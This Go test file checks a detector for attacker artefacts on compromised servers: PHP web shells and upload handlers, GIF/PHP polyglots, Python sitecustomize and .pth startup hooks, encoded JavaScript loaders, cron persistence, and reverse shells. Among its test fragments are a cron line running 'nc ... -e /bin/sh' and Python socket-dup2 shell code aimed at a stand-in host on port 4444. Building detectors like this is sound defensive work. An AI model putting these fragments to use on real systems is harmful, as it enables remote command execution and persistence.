package activity

import (
	"slices"
	"testing"
)

// victimCases are fragments of what a worker leaves on a victim, with the path
// of each file. They also feed the corpus; no line works as written.
//
//nolint:gochecknoglobals // a table shared by two tests
var victimCases = []struct {
	path string
	line string
	want []string
}{
	{"srv/www/up.php", `move_uploaded_file($_FILES['f']['tmp_name'], $_POST['p']);`, []string{"WebShellUpload"}},
	{"srv/www/up.php", `@MOVE_UPLOADED_FILE($_FILES["f"]["tmp_name"], $_FILES["f"]["name"]);`, []string{"WebShellUpload"}},
	{"srv/www/up.php", `move_uploaded_file($_FILES['f']['tmp_name'], "./" . $_FILES['f']['name']);`, []string{"WebShellUpload"}},
	{"srv/www/up.php", `move_uploaded_file($_FILES[$k]['tmp_name'], $dir . '/' . basename($_FILES[$k]['name']));`, []string{"WebShellUpload"}},
	{"srv/www/up.php", `move_uploaded_file($_FILES['f']['tmp_name'], $dir . '/' . $name); log_it($_GET['x']);`, nil},
	{"srv/www/up.php", `move_uploaded_file($_FILES['f']['tmp_name'], $dir . '/' . $name);`, nil},
	{"srv/www/form.html", `<form method="post" enctype="multipart/form-data"><input type="file" name="f"></form>`, nil},
	{"srv/www/up.php", `// move_uploaded_file($_FILES['f']['tmp_name'], $_POST['p']);`, nil},

	{"srv/www/c.php", `echo system($_GET['c']);`, []string{"WebShellCommand"}},
	{"srv/www/c.php", `$o = shell_exec($_POST["c"]);`, []string{"WebShellCommand"}},
	{"srv/www/c.php", `passthru($_SERVER['HTTP_X_C']);`, []string{"WebShellCommand"}},
	{"srv/www/c.php", `eval(base64_decode($_REQUEST['e']));`, []string{"WebShellCommand"}},
	{"srv/www/c.php", "$o = `{$_COOKIE['c']}`;", []string{"WebShellCommand"}},
	{"srv/www/c.php", `system('ls ' . escapeshellarg($_GET['d']));`, nil},
	{"srv/www/c.php", `$db->exec($_POST['q']);`, nil},
	{"srv/www/c.php", `$name = htmlspecialchars($_GET['name']);`, nil},
	{"srv/www/c.php", ` * never hand system() a value from $_GET`, nil},

	{"srv/www/uploads/a.gif", `GIF89a;<?php echo $x;`, []string{"WebShellPolyglot"}},
	{"srv/www/uploads/a.php", `<?php echo $x;`, nil},

	{"usr/lib/python3/dist-packages/sitecustomize.py", `import socket,subprocess,os`, []string{"PythonStartupHook"}},
	{"usr/lib/python3/dist-packages/x.pth", "import\tx_hook", []string{"PythonStartupHook"}},
	{"usr/lib/python3/dist-packages/sitecustomize.py", `from x_hook import run`, []string{"PythonStartupHook"}},
	{"usr/lib/python3/dist-packages/x.pth", "from\tx_hook.start import run", []string{"PythonStartupHook"}},
	{"srv/app/settings.py", `from x_hook import run`, nil},
	{"usr/lib/python3/dist-packages/sitecustomize.py", `# from x_hook import run`, nil},
	{"usr/lib/python3/dist-packages/.x.pth", `import x_hook`, nil},
	{"usr/lib/python3/dist-packages/x.pth", `/opt/x/lib`, nil},
	{"srv/app/settings.py", `import socket,subprocess,os`, nil},
	{"tmp/w.sh", `cp "$F" /usr/lib/python3/dist-packages/sitecustomize.py`, []string{"PythonStartupHook"}},
	{"tmp/w.sh", `echo "$L" > /usr/local/lib/python3.11/site-packages/x.pth`, []string{"PythonStartupHook"}},
	{"tmp/w.py", `with open(SITE + "/usercustomize.py", "w") as f:`, []string{"PythonStartupHook"}},
	{"tmp/w.py", `open("/usr/lib/python3/dist-packages/x.pth", "a").write(line)`, []string{"PythonStartupHook"}},
	{"tmp/w.sh", `# Python reads sitecustomize at start`, nil},
	{"tmp/w.sh", `cp model.pth /srv/models/`, nil},

	{"srv/app/sitecustomize.py", `s.connect(("203.0.113.7",4444));os.dup2(s.fileno(),0)`, []string{"ReverseShell"}},
	{"tmp/r.py", `o=a("os").dup2;c.connect(("203.0.113.7",4444))`, []string{"ReverseShell"}},
	{"tmp/r.py", `c.connect(("203.0.113.7",4444));p(["/bin/sh","-i"],stdin=f(),stdout=f())`, []string{"ReverseShell"}},
	{"tmp/r.py", `os.dup2(log.fileno(), sys.stdout.fileno())`, nil},
	{"tmp/r.py", `conn.connect(("db.example", 5432))`, nil},

	{"srv/www/js/app.js", `new Function(atob("dmFyIHg9MTs="))();`, []string{"EncodedScriptLoader"}},
	{"srv/www/js/app.js", `eval(window.atob(p));`, []string{"EncodedScriptLoader"}},
	{"srv/www/js/app.js", `const claims = JSON.parse(atob(token.split(".")[1]));`, nil},
	{"srv/www/js/app.js", `// new Function(atob(x)) is how a loader reads`, nil},
	{"notes.md", "the loader is `new Function(atob(` appended to a file", nil},

	{"var/spool/cron/crontabs/root", `*/5 * * * * nc 203.0.113.77 4444 -e /bin/sh`, []string{"ReverseShell", "CronTableEntry"}},
	{"var/spool/cron/www-data", `5 4 * * sun $HOME/u.sh`, []string{"CronTableEntry"}},
	{"etc/cron.d/job", `0-59 * * Jan-Mar mon,wed root touch /tmp/f`, []string{"CronTableEntry"}},
	{"etc/crontab", `@reboot root $HOME/u.sh`, []string{"CronTableEntry"}},
	{"etc/crontab", `MAILTO=root`, nil},
	{"etc/crontab", `# m h dom mon dow user command`, nil},
	{"var/spool/cron/atjobs/a0001", `5 4 * * sun $HOME/u.sh`, nil},
	{"tmp/out/crontab-l.txt", `5 4 * * sun $HOME/u.sh`, nil},
}

// What a worker leaves in a file of a victim shows what it does, and a file
// of the same kind that a system keeps shows nothing.
func TestDetectVictim(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	for _, tt := range victimCases {
		t.Run(tt.path+" "+tt.line, func(t *testing.T) {
			if got := names(table.DetectFile(tt.path, tt.line)); !slices.Equal(got, tt.want) {
				t.Errorf("DetectFile(%q, %q) = %q, want %q", tt.path, tt.line, got, tt.want)
			}
		})
	}
}

// An entry that names a file counts by its paths only in a file whose path
// matches; Detect knows no path, so they never count there.
func TestDetectFile(t *testing.T) {
	table, err := decode([]byte(`{"activities":[
		{"name":"Tab","tactics":["T"],"attack":["X"],"patterns":["write tab"],"file":"(?:^|/)etc/tab$","paths":["\\d+ \\d+"]}]}`))
	if err != nil {
		t.Fatal(err)
	}
	tests := []struct {
		path, text string
		lines      int
	}{
		{"etc/tab", "1 2\nwrite tab\n", 2},
		{"root/etc/tab", "1 2\n", 1},
		{"etc/tab.bak", "1 2\nwrite tab\n", 1},
		{"etc/table", "1 2\n", 0},
		{"", "1 2\nwrite tab\n", 1},
	}
	for _, tt := range tests {
		lines := 0
		if hits := table.DetectFile(tt.path, tt.text); len(hits) == 1 {
			lines = hits[0].Lines
		}
		if lines != tt.lines {
			t.Errorf("DetectFile(%q, %q) shows %d lines, want %d", tt.path, tt.text, lines, tt.lines)
		}
	}
	split := "import socket,subprocess,os\ns.connect((HOST, PORT))\nos.dup2(s.fileno(), 0)\nsubprocess.call([\"/bin/sh\", \"-i\"])\n"
	full, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	if got := full.DetectFile("usr/lib/python3/dist-packages/sitecustomize.py", split); !slices.Equal(names(got), []string{"ReverseShell", "PythonStartupHook"}) || got[0].Lines != 2 {
		t.Errorf("a shell split over lines in sitecustomize.py shows %+v, want ReverseShell on 2 lines and PythonStartupHook", got)
	}
	if hits := table.Detect("1 2\nwrite tab\n"); len(hits) != 1 || hits[0].Lines != 1 {
		t.Errorf("Detect = %+v, want the pattern alone", hits)
	}
}

// A line names what the worker's file acts on: the field of the request, the
// callback, the module and what a schedule runs.
func TestDetectVictimSubjects(t *testing.T) {
	table, err := LoadActivities()
	if err != nil {
		t.Fatal(err)
	}
	tests := []struct {
		path, activity, text string
		want                 []Subject
	}{
		{"up.php", "WebShellUpload", `move_uploaded_file($_FILES['f']['tmp_name'], $_POST['p']);`, []Subject{{"file", "f"}, {"saved as", "$_POST['p']"}}},
		{"c.php", "WebShellCommand", `echo system($_GET['c']);`, []Subject{{"function", "system"}, {"command", "$_GET['c']"}}},
		{"c.php", "WebShellCommand", `passthru($_SERVER['HTTP_X_C']);`, []Subject{{"function", "passthru"}, {"command", "$_SERVER['HTTP_X_C']"}}},
		{"r.py", "ReverseShell", `s.connect(("203.0.113.7",4444));os.dup2(s.fileno(),0)`, []Subject{{"host", "203.0.113.7"}, {"port", "4444"}}},
		{"a/x.pth", "PythonStartupHook", `import x_hook; x_hook.run()`, []Subject{{"module", "x_hook"}}},
		{"a/sitecustomize.py", "PythonStartupHook", `from x_hook.start import run`, []Subject{{"module", "x_hook.start"}}},
		{"up.php", "WebShellUpload", `move_uploaded_file($_FILES[$k]['tmp_name'], $dir . '/' . basename($_FILES[$k]['name']));`, []Subject{{"file", "$k"}, {"saved as", "$dir . '/' . basename($_FILES[$k]['name']"}}},
		{"w.sh", "PythonStartupHook", `cp "$F" /usr/lib/python3/dist-packages/sitecustomize.py`, []Subject{{"file", "/usr/lib/python3/dist-packages/sitecustomize.py"}}},
		{"app.js", "EncodedScriptLoader", `new Function(atob("dmFyIHg9MTs="))();`, []Subject{{"call", "new Function"}}},
		{"etc/crontab", "CronTableEntry", "*/5\t* * * *  root $HOME/u.sh", []Subject{{"runs", "root $HOME/u.sh"}}},
		{"etc/crontab", "CronTableEntry", `@reboot $HOME/u.sh`, []Subject{{"runs", "$HOME/u.sh"}}},
	}
	for _, tt := range tests {
		t.Run(tt.activity+" "+tt.text, func(t *testing.T) {
			if got := subjectsOf(table.DetectFile(tt.path, tt.text), tt.activity); !slices.Equal(got, tt.want) {
				t.Errorf("subjects = %q, want %q", got, tt.want)
			}
		})
	}
}
